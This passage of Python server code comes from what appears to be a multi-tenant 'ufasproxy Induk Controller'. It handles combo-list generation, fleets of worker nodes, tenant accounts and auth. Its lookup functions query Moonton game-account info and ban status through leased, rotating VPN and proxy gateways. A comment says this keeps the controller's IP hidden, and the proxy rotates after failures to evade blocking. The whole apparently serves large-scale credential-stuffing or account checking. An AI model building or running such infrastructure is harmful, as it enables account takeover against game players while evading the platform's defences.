            with open(tmp_p, "w", encoding="utf-8") as fh:
                json.dump(vpn_provider_expiry, fh, separators=(",", ":"))
            if os.name != "nt":
                with contextlib.suppress(OSError):
                    os.chmod(tmp_p, 0o600)
            os.replace(tmp_p, _vpn_expiry_path)

    vpn_provider_expiry: dict[str, float] = _load_vpn_expiry()
    vpn_expiry_lock = asyncio.Lock()
    _auto_idle_path = os.path.join(base_data, "auto_idle.json")

    def _load_auto_idle_cfg() -> dict[str, object]:
        cfg: dict[str, object] = {
            "enabled": True,
            "idle_minutes": 5,
            "count": 50000,
            "default_workers": 3,
            "default_tabs": 1,
            "default_browsers": 3,
            "skip_windows": True,
        }
        if not os.path.isfile(_auto_idle_path):
            return cfg
        try:
            with open(_auto_idle_path, "r", encoding="utf-8") as fh:
                raw = json.load(fh)
        except Exception:
            return cfg
        if not isinstance(raw, dict):
            return cfg
        if isinstance(raw.get("enabled"), bool):
            cfg["enabled"] = raw["enabled"]
        if isinstance(raw.get("skip_windows"), bool):
            cfg["skip_windows"] = raw["skip_windows"]
        try:
            if raw.get("idle_minutes") is not None:
                cfg["idle_minutes"] = max(1, min(120, int(raw["idle_minutes"])))
        except (TypeError, ValueError):
            pass
        try:
            if raw.get("count") is not None:
                cfg["count"] = max(1000, min(200000, int(raw["count"])))
        except (TypeError, ValueError):
            pass
        try:
            if raw.get("default_workers") is not None:
                cfg["default_workers"] = max(1, min(30, int(raw["default_workers"])))
        except (TypeError, ValueError):
            pass
        try:
            if raw.get("default_tabs") is not None:
                cfg["default_tabs"] = max(1, min(6, int(raw["default_tabs"])))
        except (TypeError, ValueError):
            pass
        try:
            if raw.get("default_browsers") is not None:
                cfg["default_browsers"] = max(0, min(8, int(raw["default_browsers"])))
        except (TypeError, ValueError):
            pass
        return cfg

    def _save_auto_idle_cfg() -> None:
        with contextlib.suppress(OSError):
            os.makedirs(base_data, exist_ok=True)
            tmp_p = f"{_auto_idle_path}.tmp.{secrets.token_hex(4)}"
            with open(tmp_p, "w", encoding="utf-8") as fh:
                json.dump(auto_idle_cfg, fh, separators=(",", ":"))
            if os.name != "nt":
                with contextlib.suppress(OSError):
                    os.chmod(tmp_p, 0o600)
            os.replace(tmp_p, _auto_idle_path)

    auto_idle_cfg: dict[str, object] = _load_auto_idle_cfg()
    idle_since: dict[str, float] = {}
    manual_stopped_vids: set[str] = set()
    manual_stopped_at: dict[str, float] = {}
    auto_idle_in_flight: set[str] = set()
    auto_idle_cooldown: dict[str, float] = {}
    auto_idle_recent: list[dict] = []
    do_jobs: dict[str, dict] = {}
    do_create_lock = asyncio.Lock()
    do_replace_lock = asyncio.Lock()
    pending_do_rpcs: dict[str, tuple[str, asyncio.Future]] = {}
    state_backup_ts: dict[str, float] = {}
    restore_locks: dict[str, asyncio.Lock] = {}
    app_closing = [False]
    gw_override: dict[str, str] = {"url": "", "tok": ""}
    gw_call_errors: deque[dict] = deque(maxlen=15)
    _lookup_state: dict[str, object] = {"exec": None, "dm": None, "dm_mtime": -1.0, "closing": False}
    _lookup_proxy_state: dict[str, object] = {"gw_url": "", "lease_id": "", "proxy_url": "", "expires_at": 0.0, "last_hb": 0.0}
    _lookup_init_lock = __import__("threading").Lock()
    _lookup_proxy_lock = __import__("threading").Lock()

    def _is_owner(user: dict | None) -> bool:
        return bool(user and str(user.get("role") or "") == "owner")

    def _tenant_of(user: dict | None) -> str:
        return str((user or {}).get("username") or resolved_user)

    def _list_scope_owner(user: dict | None) -> str | None:
        return None if _is_owner(user) else _tenant_of(user)

    def _tenant_subdir(owner_user: str | None, subdir: str) -> str:
        eff = (owner_user or resolved_user).strip() or resolved_user
        if eff == resolved_user:
            return os.path.join(base_data, subdir)
        return os.path.join(base_data, "tenants", eff, subdir)

    def _get_bank_lock(owner_user: str | None = None) -> asyncio.Lock:
        eff = (owner_user or resolved_user).strip() or resolved_user
        lk = bank_locks.get(eff)
        if lk is None:
            lk = asyncio.Lock()
            bank_locks[eff] = lk
        return lk

    def _get_withdraw_set(owner_user: str | None = None) -> set[str]:
        eff = (owner_user or resolved_user).strip() or resolved_user
        return in_flight_withdraw.setdefault(eff, set())

    async def _on_gen_job_done(job: dict) -> None:
        await hub.broadcast_ui(
            {
                "type": "gen_updated",
                "job_id": str(job.get("job_id") or ""),
                "status": str(job.get("status") or ""),
                "filename": str(job.get("filename") or ""),
            },
            owner_user=str(job.get("owner_user") or resolved_user),
            include_owner=True,
        )

    gen_mgr = GenQueueManager(
        names_db_path=os.path.join(os.path.dirname(os.path.abspath(__file__)), "names_db.json"),
        seen_db_path=os.path.join(base_data, "combo_seen.db"),
        tenant_files_dir_fn=lambda u: _tenant_subdir(u, "files"),
        on_job_done=_on_gen_job_done,
    )

    _do_ssh_key_lock = __import__("threading").Lock()

    def _load_or_create_do_ssh_key() -> tuple[str, str]:
        with _do_ssh_key_lock:
            os.makedirs(base_data, exist_ok=True)
            priv_p = os.path.join(base_data, "do_ssh_ed25519")
            pub_p = os.path.join(base_data, "do_ssh_ed25519.pub")
            if os.path.isfile(priv_p) and os.path.isfile(pub_p):
                priv_s = open(priv_p, "r", encoding="utf-8").read().strip()
                pub_s = open(pub_p, "r", encoding="utf-8").read().strip()
                if priv_s and pub_s:
                    return priv_s + "\n", pub_s
            import asyncssh as _ash
            k = _ash.generate_private_key("ssh-ed25519", comment="induk-do")
            priv_s = k.export_private_key().decode("ascii").strip() + "\n"
            pub_s = k.export_public_key("openssh").decode("ascii").strip()
            tmp_pk = f"{priv_p}.tmp.{secrets.token_hex(4)}"
            tmp_pb = f"{pub_p}.tmp.{secrets.token_hex(4)}"
            with open(tmp_pk, "w", encoding="utf-8", newline="\n") as fh:
                fh.write(priv_s)
            if os.name != "nt":
                with contextlib.suppress(OSError):
                    os.chmod(tmp_pk, 0o600)
            os.replace(tmp_pk, priv_p)
            with open(tmp_pb, "w", encoding="utf-8", newline="\n") as fh:
                fh.write(pub_s + "\n")
            if os.name != "nt":
                with contextlib.suppress(OSError):
                    os.chmod(tmp_pb, 0o644)
            os.replace(tmp_pb, pub_p)
            return priv_s, pub_s

    def _load_extra_do_pubkeys() -> list[str]:
        p = os.path.join(base_data, "extra_ssh_keys.pub")
        if not os.path.isfile(p):
            return []
        keys: list[str] = []
        with contextlib.suppress(OSError):
            with open(p, "r", encoding="utf-8", errors="ignore") as fh:
                for raw_ln in fh:
                    s = raw_ln.strip()
                    if s and not s.startswith("#") and s.startswith(("ssh-", "ecdsa-", "sk-")) and len(s.split()) >= 2:
                        keys.append(s)
        return keys

    def _invalidate_token_cache(vid: str | None = None) -> None:
        if vid is None:
            token_hash_cache.clear()
        else:
            for th, owner in [item for item in token_hash_cache.items() if item[1] == vid]:
                token_hash_cache.pop(th, None)

    def _gw_sync_post(gw_url: str, gw_tok: str, path: str, payload: dict, timeout_s: float = 15.0) -> tuple[int, dict]:
        req = urllib.request.Request(
            f"{gw_url}{path}",
            data=json.dumps(payload).encode("utf-8"),
            headers={"Accept": "application/json", "Content-Type": "application/json", "Authorization": f"Bearer {gw_tok}"},
            method="POST",
        )
        try:
            with urllib.request.urlopen(req, timeout=timeout_s) as r:
                raw = r.read().decode("utf-8", "replace")
                return int(getattr(r, "status", 200)), (json.loads(raw) if raw.strip() else {})
        except urllib.error.HTTPError as he:
            code = int(he.code)
            with contextlib.suppress(Exception):
                he.close()
            return code, {}
        except Exception:
            return 502, {}

    def _acquire_lookup_proxy_sync() -> tuple[bool, str]:
        # DataImpulse HTTP proxies reject non-80/443 Moonton game ports (403 PORT_BLOCKED), so lookup only uses TrueProxies/ProxyRack or VPN Gateway.
        pool = _resolve_gw_pool()
        hyb_enabled_lk = bool(hybrid_cfg.get("enabled"))
        hyb_max_vpn_lk = int(hybrid_cfg.get("max_vpn_slots") or 0) if hyb_enabled_lk else 0
        lookup_proxies = (
            [u for u in list(hybrid_cfg.get("proxies") or []) if _is_lookup_capable_proxy(u)]
            if hyb_enabled_lk
            else []
        )
        if lookup_proxies and ((not pool) or hyb_max_vpn_lk < 0):
            with _lookup_proxy_lock:
                now = time.time()
                px = str(_lookup_proxy_state.get("proxy_url") or "")
                exp_at = float(_lookup_proxy_state.get("expires_at") or 0.0)
                failed = bool(_lookup_proxy_state.get("needs_rotate")) or int(_lookup_proxy_state.get("fail_streak") or 0) >= 1
                if (
                    not failed
                    and str(_lookup_proxy_state.get("gw_url") or "") == "hybrid:lookup"
                    and px
                    and exp_at - 90.0 > now
                ):
                    return True, px
                if failed and px:
                    _record_tprx_rotation(px, reason="lookup_fail")
                new_px = _mint_hybrid_slot_proxy(lookup_proxies, avoid=(px if failed else ""))
                if new_px:
                    _lookup_proxy_state.update({
                        "gw_url": "hybrid:lookup",
                        "lease_id": "",
                        "proxy_url": new_px,
                        "expires_at": now + 420.0,
                        "last_hb": now,
                        "fail_streak": 0,
                        "needs_rotate": False,
                        "gw_backoff_until": 0.0,
                    })
                    return True, new_px
        if not pool:
            if os.environ.get("INDUK_LOOKUP_ALLOW_DIRECT") == "1":
                return False, ""
            raise RuntimeError("VPN gateway pool not configured for lookup")
        pool_by_url = {g["url"]: g["token"] for g in pool}
        with _lookup_proxy_lock:
            now = time.time()
            cur_gw = str(_lookup_proxy_state.get("gw_url") or "").rstrip("/")
            lid = str(_lookup_proxy_state.get("lease_id") or "")
            px = str(_lookup_proxy_state.get("proxy_url") or "")
            exp_at = float(_lookup_proxy_state.get("expires_at") or 0.0)
            last_hb = float(_lookup_proxy_state.get("last_hb") or 0.0)
            needs_rot = bool(_lookup_proxy_state.get("needs_rotate")) or int(_lookup_proxy_state.get("fail_streak") or 0) >= 2
            if cur_gw in pool_by_url and lid and px and exp_at - 90.0 > now:
                if needs_rot:
                    st_r, d_r = _gw_sync_post(
                        cur_gw, pool_by_url[cur_gw], "/rotate",
                        {"lease_id": lid, "proxy": px}, timeout_s=20.0,
                    )
                    rot_px = str(d_r.get("proxy") or "").strip() if (200 <= st_r < 300 and isinstance(d_r, dict)) else ""
                    if rot_px:
                        _lookup_proxy_state["proxy_url"] = rot_px
                        _lookup_proxy_state["expires_at"] = float(d_r.get("expires_at") or (now + 420.0))
                        _lookup_proxy_state["last_hb"] = now
                        _lookup_proxy_state["fail_streak"] = 0
                        _lookup_proxy_state["needs_rotate"] = False
                        _lookup_proxy_state["gw_backoff_until"] = 0.0
                        return True, rot_px
                    _lookup_proxy_state.update({"lease_id": "", "proxy_url": "", "needs_rotate": False})
                elif now - last_hb >= 150.0:
                    st_hb, d_hb = _gw_sync_post(cur_gw, pool_by_url[cur_gw], "/heartbeat", {"lease_id": lid, "ttl_s": 420}, timeout_s=8.0)
                    if 200 <= st_hb < 300 and d_hb.get("ok"):
                        _lookup_proxy_state["expires_at"] = float(d_hb.get("expires_at") or (now + 420.0))
                        _lookup_proxy_state["last_hb"] = now
                        return True, px
                else:
                    return True, px
            allow_direct = os.environ.get("INDUK_LOOKUP_ALLOW_DIRECT") == "1"
            if allow_direct and now < float(_lookup_proxy_state.get("gw_backoff_until") or 0.0):
                return False, ""
            for g in pool:
                st_l, d_l = _gw_sync_post(
                    g["url"], g["token"], "/lease",
                    {"count": 1, "ttl_s": 420, "client": "induk:lookup", "replace_client": True},
                    timeout_s=25.0,
                )
                proxies = d_l.get("proxies") if isinstance(d_l, dict) else None
                if 200 <= st_l < 300 and d_l.get("lease_id") and isinstance(proxies, list) and proxies:
                    p0 = proxies[0]
                    new_px = (
                        p0 if isinstance(p0, str)
                        else (p0.get("proxy_url") or p0.get("http_url") or "") if isinstance(p0, dict)
                        else ""
                    ).strip()
                    if new_px:
                        _lookup_proxy_state.update({
                            "gw_url": g["url"],
                            "lease_id": str(d_l["lease_id"]),
                            "proxy_url": new_px,
                            "expires_at": float(d_l.get("expires_at") or (now + 420.0)),
                            "last_hb": now,
                            "fail_streak": 0,
                            "needs_rotate": False,
                            "gw_backoff_until": 0.0,
                        })
                        return True, new_px
            if allow_direct:
                _lookup_proxy_state["gw_backoff_until"] = now + 15.0
                return False, ""
        raise RuntimeError("VPN lookup proxy unavailable")

    def _run_server_valid_lookup(guid: int, sess: str, upas: str) -> dict | None:
        """Execute Moonton game-server info & ban lookup via VPN gateway so Induk IP stays hidden."""
        import sys as _sys

        if resolved_repo and resolved_repo not in _sys.path:
            _sys.path.insert(0, resolved_repo)
        import info as _info_mod

        with _lookup_init_lock:
            dm_inst = _lookup_state["dm"]
            dev_cand = os.path.join(resolved_repo, "devices.txt")
            if not os.path.isfile(dev_cand):
                dev_cand = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "devices.txt")
            dev_mtime = os.path.getmtime(dev_cand) if os.path.isfile(dev_cand) else -1.0
            if (
                dm_inst is None
                or _lookup_state.get("dm_mtime") != dev_mtime
                or (len(getattr(dm_inst, "devices", ())) <= 1 and os.path.isfile(dev_cand))
            ):
                try:
                    dm_inst = _info_mod.DeviceManager(dev_cand)
                except Exception as exc:
                    LOG.warning("server DeviceManager load failed (%s): %s", dev_cand, exc)
                    dm_inst = _info_mod.DeviceManager("")
                _lookup_state["dm"] = dm_inst
                _lookup_state["dm_mtime"] = dev_mtime
        use_px, px_url = _acquire_lookup_proxy_sync()
        set_px = getattr(_info_mod, "set_lookup_proxy", None)
        if set_px is not None:
            set_px(px_url if use_px else "")
        res_info = None
        gfui = getattr(_info_mod, "get_full_upas_info", None)
        gpi = getattr(_info_mod, "get_player_info", None)
        try:
            try:
                if gfui is not None:
                    res_info = gfui(guid, sess, dm_inst, upas)
                elif gpi is not None:
                    res_info = gpi(guid, sess, dm_inst, 5)
            except (ConnectionError, TimeoutError, OSError) as exc:
                LOG.warning("server lookup_valid transport err (guid=%s): %s", guid, exc)
                if use_px:
                    with _lookup_proxy_lock:
                        _lookup_proxy_state["needs_rotate"] = True
            except Exception as exc:
                LOG.warning("server lookup_valid err (guid=%s): %s", guid, exc)
            # get_full_upas_info already checks account ban internally; run standalone ban check only when gfui wasn't available
            if res_info is None and gfui is None:
                cab = getattr(_info_mod, "_check_account_ban", None)
                if cab is not None:
                    try:
                        b_ok, bi_fb, _ = cab(guid, sess, dm_inst, "and", time.monotonic() + 5.0)
                        if b_ok:
                            return {"status": "success", "full_data": {"ban_seen": True, "ban_info": bi_fb}}
                    except Exception:
                        pass
            if res_info is not None:
                with _lookup_proxy_lock:
                    _lookup_proxy_state["fail_streak"] = 0
            else:
                with _lookup_proxy_lock:
                    streak = int(_lookup_proxy_state.get("fail_streak") or 0) + 1
                    _lookup_proxy_state["fail_streak"] = streak
                    rot_thresh = 1 if str(_lookup_proxy_state.get("gw_url") or "") == "hybrid:lookup" else 2
                    rotated = bool(use_px and streak >= rot_thresh)
                    if rotated:
                        _lookup_proxy_state["needs_rotate"] = True
                        _lookup_proxy_state["fail_streak"] = 0
                px_host = px_url.rsplit("@", 1)[-1] if px_url else "direct"
                LOG.warning(
                    "server lookup_valid returned None (guid=%s, streak=%d, proxy=%s%s)",
                    guid,
                    streak,
                    px_host,
                    ", rotating proxy" if rotated else "",
                )
        finally:
            if use_px and set_px is not None:
                set_px("")
        return res_info

    def _get_job_lock(jid: str) -> asyncio.Lock:
        lk = job_locks.get(jid)
        if lk is None:
            if len(job_locks) >= 256:
                for k in list(job_locks.keys())[:128]:
                    if not job_locks[k].locked():
                        job_locks.pop(k, None)
            lk = asyncio.Lock()
            job_locks[jid] = lk
        return lk

    @asynccontextmanager
    async def lifespan(app: FastAPI):
        io_exec = ThreadPoolExecutor(max_workers=64, thread_name_prefix="induk_io")
        gw_exec = ThreadPoolExecutor(max_workers=160, thread_name_prefix="induk_gw")
        gw_exec_ref[0] = gw_exec
        asyncio.get_running_loop().set_default_executor(io_exec)
        os.makedirs(base_data, exist_ok=True)
        await db.init()
        _, bootstrap_pw = await db.ensure_owner_user(resolved_user, resolved_pass or None)
        if bootstrap_pw:
            boot_path = os.path.join(base_data, ".owner_bootstrap_password")
            tmp_bp = f"{boot_path}.tmp.{secrets.token_hex(4)}"
            with open(tmp_bp, "w", encoding="utf-8") as bf:
                bf.write(bootstrap_pw + "\n")
            if os.name != "nt":
                with contextlib.suppress(OSError):
                    os.chmod(tmp_bp, 0o600)
            os.replace(tmp_bp, boot_path)
            LOG.warning("No INDUK_PASS set; generated bootstrap owner password in %s", boot_path)
        with contextlib.suppress(Exception):
            revoked_ui_tokens.update(await db.load_revoked_ui_tokens())
        with contextlib.suppress(Exception):
            await db.prune_old_commands()
        gen_mgr.start()
        sb_task: asyncio.Task[None] | None = None
        if state_backup_interval_s > 0:
            async def _state_backup_loop() -> None:
                while True:
                    await asyncio.sleep(float(state_backup_interval_s))
                    try:
                        await _backup_running_states_once()
                    except asyncio.CancelledError:
                        raise
                    except Exception as exc:
                        LOG.warning("Periodic running-state backup failed: %s", exc)

            sb_task = asyncio.create_task(_state_backup_loop())
        ai_task: asyncio.Task[None] | None = None
        if auto_idle_poll_s > 0:
            async def _auto_idle_loop() -> None:
                while not app_closing[0]:
                    await asyncio.sleep(float(auto_idle_poll_s))
                    try:
                        await _auto_idle_tick_once()
                    except asyncio.CancelledError:
                        raise
                    except Exception as exc:
                        LOG.warning("Auto-idle loop tick failed: %s", exc)

            ai_task = asyncio.create_task(_auto_idle_loop())
        try:
            yield
        finally:
            app_closing[0] = True
            if ai_task is not None:
                ai_task.cancel()
                with contextlib.suppress(asyncio.CancelledError, Exception):
                    await ai_task
            if sb_task is not None:
                sb_task.cancel()
                with contextlib.suppress(asyncio.CancelledError, Exception):
                    await sb_task
            await gen_mgr.stop()
            t_bcast = bcast_state.get("timer")
            if t_bcast is not None:
                with contextlib.suppress(Exception):
                    t_bcast.cancel()
            for t in list(ssh_tasks):
                t.cancel()
            if ssh_tasks:
                await asyncio.gather(*ssh_tasks, return_exceptions=True)
            with _lookup_init_lock:
                _lookup_state["closing"] = True
                lexec = _lookup_state.get("exec")
                _lookup_state["exec"] = None
            with _lookup_proxy_lock:
                lk_lid = str(_lookup_proxy_state.get("lease_id") or "")
                lk_gw = str(_lookup_proxy_state.get("gw_url") or "")
                _lookup_proxy_state.update({"lease_id": "", "proxy_url": "", "expires_at": 0.0})
            if lk_lid:
                tu, tt = _lookup_gw_creds(lk_gw) if lk_gw else ("", "")
                with contextlib.suppress(Exception):
                    await _gw_http_call(
                        "POST", "/release", {"lease_id": lk_lid}, timeout_s=2.0, retries=1,
                        gw_url_override=(tu if len(_resolve_gw_pool()) > 1 and tu else ""),
                        gw_tok_override=(tt if len(_resolve_gw_pool()) > 1 and tu else ""),
                    )
            if isinstance(lexec, ThreadPoolExecutor):
                lexec.shutdown(wait=False, cancel_futures=True)
            gw_exec_ref[0] = None
            gw_exec.shutdown(wait=False, cancel_futures=True)
            await hub.close_all()
            for st_box in (_hybrid_save_state, _broker_save_state):
                tmr = st_box.get("timer")
                if tmr is not None:
                    with contextlib.suppress(Exception):
                        tmr.cancel()
                    st_box["timer"] = None
            if _hybrid_save_state.get("dirty"):
                _save_hybrid_cfg_locked(force=True)
            if _broker_save_state.get("dirty"):
                _save_broker_leases_locked(force=True)
            with contextlib.suppress(Exception):
                await db.checkpoint_wal()
            await db.close()
            io_exec.shutdown(wait=False, cancel_futures=True)

    _enable_docs = os.environ.get("INDUK_ENABLE_DOCS") == "1"
    app = FastAPI(
        title="ufasproxy Induk Controller",
        lifespan=lifespan,
        docs_url="/docs" if _enable_docs else None,
        redoc_url="/redoc" if _enable_docs else None,
        openapi_url="/openapi.json" if _enable_docs else None,
    )
    app.add_middleware(GZipMiddleware, minimum_size=1024, compresslevel=1)

    @app.middleware("http")
    async def _security_headers(request: Request, call_next):
        ip = _client_ip(request)
        if ip and ip != "testclient":
            try:
                http_limiter.check(ip)
                http_limiter.record_fail(ip)
            except HTTPException:
                return JSONResponse({"detail": "Too many requests"}, status_code=429, headers={"Retry-After": "60"})
        p_path = request.url.path
        if p_path == "/api/v1/system/restore":
            max_b = 260 * 1024 * 1024
        elif p_path.startswith(("/api/v1/files/", "/api/v1/jobs/", "/api/v1/agent/", "/api/v1/bank/")):
            max_b = 150 * 1024 * 1024
        elif p_path == "/api/v1/vpn/gateway/auths/add":
            max_b = 20 * 1024 * 1024
        else:
            max_b = 1024 * 1024
        raw_cl = request.headers.get("content-length")
        if raw_cl:
            if not (raw_cl.isascii() and raw_cl.isdigit()):
                return JSONResponse({"detail": "Invalid Content-Length"}, status_code=400)
            if int(raw_cl) > max_b:
                return JSONResponse({"detail": "Payload Too Large"}, status_code=413)
        elif request.method.upper() in ("POST", "PUT", "PATCH"):
            orig_receive = request._receive
            rx_state = [0]

            async def _limited_receive():
                msg = await orig_receive()
                if msg.get("type") == "http.request":
                    rx_state[0] += len(msg.get("body") or b"")
                    if rx_state[0] > max_b:
                        raise _BodyTooLargeError()
                return msg

            request._receive = _limited_receive
        try:
            resp = await call_next(request)
        except _BodyTooLargeError:
            return JSONResponse({"detail": "Payload Too Large"}, status_code=413)
        resp.headers.setdefault("X-Content-Type-Options", "nosniff")
        resp.headers.setdefault("X-Frame-Options", "DENY")
        resp.headers.setdefault("Referrer-Policy", "strict-origin-when-cross-origin" if ts_enabled else "no-referrer")
        resp.headers.setdefault("Permissions-Policy", "geolocation=(), microphone=(), camera=()")
        resp.headers.setdefault("Content-Security-Policy", _UI_CSP_TURNSTILE if ts_enabled else _UI_CSP)
        if _is_https_request(request.headers, request.url.scheme, request.client.host if request.client else ""):
            resp.headers.setdefault("Strict-Transport-Security", "max-age=31536000; includeSubDomains")
        if request.url.path.startswith("/api/") or request.url.path == "/":
            resp.headers.setdefault("Cache-Control", "no-store, max-age=0")
            resp.headers.setdefault("Pragma", "no-cache")
        return resp
    app.state.db = db
    app.state.hub = hub
    app.state.data_dir = base_data
    app.state.repo_dir = resolved_repo
    app.state.api_key = resolved_key
    app.state.username = resolved_user

    async def _basic_auth_user(auth_header: str | None) -> dict | None:
        if ts_enabled or not auth_header:
            return None
        parts = auth_header.split(None, 1)
        if len(parts) != 2 or parts[0].lower() != "basic":
            return None
        try:
            decoded = base64.b64decode(parts[1].strip(), validate=True).decode("utf-8")
        except (binascii.Error, UnicodeDecodeError):
            return None
        if ":" not in decoded:
            return None
        u, p = decoded.split(":", 1)
        uname = u.strip()
        ukey = f"u:{uname.lower()}" if uname else ""
        if ukey:
            user_limiter.check(ukey)
        user = await db.authenticate_user(uname, p)
        if user is None:
            if ukey:
                user_limiter.record_fail(ukey)
            return None
        if ukey:
            user_limiter.reset(ukey)
        return user

    async def _owner_api_key_user() -> dict:
        u = await db.get_user(resolved_user)
        if u is not None:
            return u
        return {
            "username": resolved_user,
            "role": "owner",
            "tier": "owner",
            "max_vpn_slots": 0,
            "max_vps": 0,
            "telegram_chat_id": "",
            "status": "active",
            "expires_at": 0.0,
            "token_version": 1,
        }

    def _issue_ui_token(user: dict, ttl_s: float = _UI_SESSION_TTL) -> str:
        exp = int(time.time() + min(86400.0, max(60.0, float(ttl_s))))
        u_b64 = base64.urlsafe_b64encode(str(user["username"]).encode("utf-8")).decode("ascii").rstrip("=")
        tv = int(user.get("token_version") or 1)
        payload = f"{exp}.{u_b64}.{tv}.{secrets.token_hex(12)}"
        sig = hmac.new(_ui_sign_key, payload.encode("ascii"), hashlib.sha256).hexdigest()
        return f"{payload}.{sig}"

    def _csrf_for_token(tok: str | None) -> str:
        if not tok:
            return ""
        return hmac.new(_ui_sign_key, f"csrf:{tok}".encode("utf-8"), hashlib.sha256).hexdigest()[:32]

    def _verify_ui_token(tok: str | None) -> dict | None:
        if not tok:
            return None
        th = hashlib.sha256(tok.encode("utf-8")).hexdigest()
        if tok in revoked_ui_tokens or th in revoked_ui_tokens:
            return None
        parts = tok.split(".")
        if len(parts) != 5 or not parts[0].isdigit() or not parts[1] or not parts[2].isdigit() or not parts[3] or not parts[4]:
            return None
        now_i = int(time.time())
        exp_i = int(parts[0])
        if exp_i <= now_i or (exp_i - now_i) > 86460:
            return None
        payload = f"{parts[0]}.{parts[1]}.{parts[2]}.{parts[3]}".encode("ascii")
        expected_sig = hmac.new(_ui_sign_key, payload, hashlib.sha256).hexdigest()
        if not hmac.compare_digest(parts[4], expected_sig):
            return None
        pad = "=" * (-len(parts[1]) % 4)
        try:
            uname = base64.urlsafe_b64decode((parts[1] + pad).encode("ascii")).decode("utf-8")
        except Exception:
            return None
        return {"username": uname, "token_version": int(parts[2]), "exp": exp_i}

    async def _resolve_user_from_token(tok: str | None) -> dict | None:
        info = _verify_ui_token(tok)
        if info is None:
            return None
        u = await db.get_user(info["username"])
        if u is None or str(u.get("status")) != "active":
            return None
        if int(u.get("token_version") or 1) != int(info["token_version"]):
            return None
        exp = float(u.get("expires_at") or 0.0)
        if exp > 0.0 and exp <= time.time():
            return None
        return u

    async def require_ui_auth(
        request: Request,
        x_api_key: str | None = Header(default=None, alias="X-API-Key"),
        x_ui_token: str | None = Header(default=None, alias="X-UI-Token"),
        x_csrf_token: str | None = Header(default=None, alias="X-CSRF-Token"),
        authorization: str | None = Header(default=None, alias="Authorization"),
    ) -> dict:
        ip = _client_ip(request)
        limiter.check(ip)
        header_tok = x_ui_token or _bearer_token(authorization)
        key_ok = bool(resolved_key and x_api_key and hmac.compare_digest(x_api_key, resolved_key))
        cookie_tok = request.cookies.get(_UI_SESSION_COOKIE)
        explicit_auth = bool(x_api_key or x_ui_token or authorization)

        user: dict | None = None
        via_cookie = False
        if header_tok:
            user = await _resolve_user_from_token(header_tok)
        if user is None and key_ok:
            user = await _owner_api_key_user()
        if user is None and authorization:
            user = await _basic_auth_user(authorization)
        if user is None and not explicit_auth and cookie_tok:
            user = await _resolve_user_from_token(cookie_tok)
            if user is not None:
                via_cookie = True

        if user is None:
            limiter.record_fail(ip)
            raise HTTPException(status_code=401, detail="Invalid credentials")
        if via_cookie:
            if not _same_origin_ok(request.headers, request.client.host if request.client else ""):
                raise HTTPException(status_code=403, detail="Cross-origin request denied")
            if request.method.upper() not in ("GET", "HEAD", "OPTIONS"):
                exp_csrf = _csrf_for_token(cookie_tok)
                if not (x_csrf_token and exp_csrf and hmac.compare_digest(x_csrf_token, exp_csrf)):
                    raise HTTPException(status_code=403, detail="CSRF token mismatch")
        limiter.reset(ip)
        request.state.user = user
        return user

    async def require_owner_auth(user: dict = Depends(require_ui_auth)) -> dict:
        if str(user.get("role") or "") != "owner":
            raise HTTPException(status_code=403, detail="Owner access required")
        return user

    async def _verify_agent_token_cached(raw_tok: str) -> str | None:
        if not raw_tok:
            return None
        cand = hashlib.sha256(raw_tok.encode("utf-8")).hexdigest()
        matched_vid: str | None = None
        for th, vid in list(token_hash_cache.items()):
            if hmac.compare_digest(th, cand):
                matched_vid = vid
        if matched_vid is not None:
            return matched_vid
        vid = await db.verify_agent_token(raw_tok)
        if vid:
            token_hash_cache[cand] = vid
        return vid

    async def _touch_seen_throttled(vid: str, state: str | None = None) -> None:
        now = time.time()
        entry = live_nodes.setdefault(vid, {})
        prev_st = entry.get("state")
        entry["last_seen"] = now
        if state:
            entry["state"] = state
        last_db = float(entry.get("last_db_seen") or 0.0)
        if state != prev_st or (now - last_db) >= 20.0:
            entry["last_db_seen"] = now
            await db.touch_seen(vid, state=state)

    async def _assert_agent_active(vps_id: str) -> str:
        eff_owner = await db.get_node_owner(vps_id) or resolved_user
        if eff_owner != resolved_user:
            u_rec = await db.get_user(eff_owner)
            is_own = bool(u_rec and str(u_rec.get("role") or "") == "owner")
            if not is_own:
                exp_at = float((u_rec or {}).get("expires_at") or 0.0)
                if u_rec is None or str(u_rec.get("status") or "") != "active" or (exp_at > 0 and exp_at <= time.time()):
                    raise HTTPException(status_code=403, detail="Account suspended or expired")
        return eff_owner

    async def require_agent_auth(
        request: Request,
        authorization: str | None = Header(default=None, alias="Authorization"),
    ) -> str:
        ip = _client_ip(request)
        agent_limiter.check(ip)
        tok = _bearer_token(authorization)
        vps_id = await _verify_agent_token_cached(tok)
        if not vps_id:
            agent_limiter.record_fail(ip)
            raise HTTPException(status_code=401, detail="Invalid agent token")
        agent_limiter.reset(ip)
        await _assert_agent_active(vps_id)
        return vps_id

    async def require_gen_cli_auth(
        request: Request,
        x_gen_token: str | None = Header(default=None, alias="X-Gen-Token"),
        x_api_key: str | None = Header(default=None, alias="X-API-Key"),
        x_ui_token: str | None = Header(default=None, alias="X-UI-Token"),
        authorization: str | None = Header(default=None, alias="Authorization"),
    ) -> dict:
        ip = _client_ip(request)
        gen_cli_limiter.check(ip)
        bearer = _bearer_token(authorization)
        raw_gen = (x_gen_token or (bearer if bearer.startswith("gcli_") else "")).strip()
        if raw_gen:
            tok_rec = await db.verify_gen_cli_token(raw_gen)
            if tok_rec is None:
                gen_cli_limiter.record_fail(ip)
                raise HTTPException(status_code=401, detail="Invalid or revoked gen CLI token")
            gen_cli_limiter.reset(ip)
            return tok_rec
        # Also allow explicit Owner API key or Owner UI token (never VIP UI tokens or cookies)
        if resolved_key and x_api_key and hmac.compare_digest(x_api_key, resolved_key):
            gen_cli_limiter.reset(ip)
            return {"token_id": "owner_api_key", "label": "owner-api-key", "owner_user": resolved_user, "max_count": 50000, "expires_at": 0.0}
        ui_tok = x_ui_token or (bearer if bearer and not bearer.startswith("gcli_") else "")
        if ui_tok:
            u = await _resolve_user_from_token(ui_tok)
            if u is not None and str(u.get("role") or "") == "owner":
                gen_cli_limiter.reset(ip)
                return {"token_id": f"owner_ui:{u['username']}", "label": f"owner:{u['username']}", "owner_user": str(u["username"]), "max_count": 50000, "expires_at": 0.0}
        gen_cli_limiter.record_fail(ip)
        raise HTTPException(status_code=401, detail="Gen CLI token required")

    app.state.require_ui_auth = require_ui_auth
    app.state.require_owner_auth = require_owner_auth
    app.state.require_agent_auth = require_agent_auth

    async def _push_command_to_node(
        vps_id: str,
        cmd_type: str,
        payload: dict,
